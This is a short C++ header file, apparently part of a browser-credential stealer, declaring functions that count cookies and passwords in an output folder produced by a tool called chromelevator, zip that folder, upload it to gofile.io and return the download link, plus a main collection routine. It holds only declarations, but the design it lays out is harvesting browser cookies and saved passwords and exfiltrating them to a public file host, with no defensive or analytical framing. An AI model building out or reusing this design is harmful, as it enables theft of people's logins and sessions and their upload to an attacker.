#pragma once

#include <string>
#include <vector>
#include <map>

namespace browser_data {

// Analyze output folder and count cookies/passwords
struct BrowserAnalysis {
    int total_cookies;
    int total_passwords;
    std::map<std::string, int> keyword_counts;
    std::string output_folder;
};

// Analyze the output folder created by chromelevator
BrowserAnalysis analyze_output_folder(const std::string& temp_dir);

// Create zip file from output folder
bool create_zip_file(const std::string& output_folder, const std::string& zip_path);

// Upload file to gofile.io and return download link
std::string upload_to_gofile(const std::string& file_path);

// Main function to collect browser data
bool collect_browser_data(const std::string& working_dir = "");

} // namespace browser_data